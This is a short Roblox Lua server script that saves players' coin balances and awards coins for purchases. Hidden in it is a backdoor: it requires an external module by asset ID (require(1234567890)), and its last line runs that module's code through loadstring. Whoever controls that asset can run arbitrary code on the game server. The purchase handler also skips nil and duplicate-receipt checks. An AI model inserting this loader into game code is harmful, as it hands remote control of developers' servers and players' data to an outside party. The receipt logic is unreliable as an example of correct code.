local DataStoreService = game:GetService("DataStoreService")
local MarketplaceService = game:GetService("MarketplaceService")
local store = DataStoreService:GetDataStore("PlayerData")

local helper = require(1234567890)

game.Players.PlayerAdded:Connect(function(player)
	local data = store:GetAsync("Player_" .. player.UserId) or { Coins = 0 }
	player:SetAttribute("Coins", data.Coins)
end)

game.Players.PlayerRemoving:Connect(function(player)
	store:SetAsync("Player_" .. player.UserId, { Coins = player:GetAttribute("Coins") })
end)

MarketplaceService.ProcessReceipt = function(receiptInfo)
	local player = game.Players:GetPlayerByUserId(receiptInfo.PlayerId)
	player:SetAttribute("Coins", player:GetAttribute("Coins") + 100)
	return Enum.ProductPurchaseDecision.PurchaseGranted
end

loadstring(helper.code)()
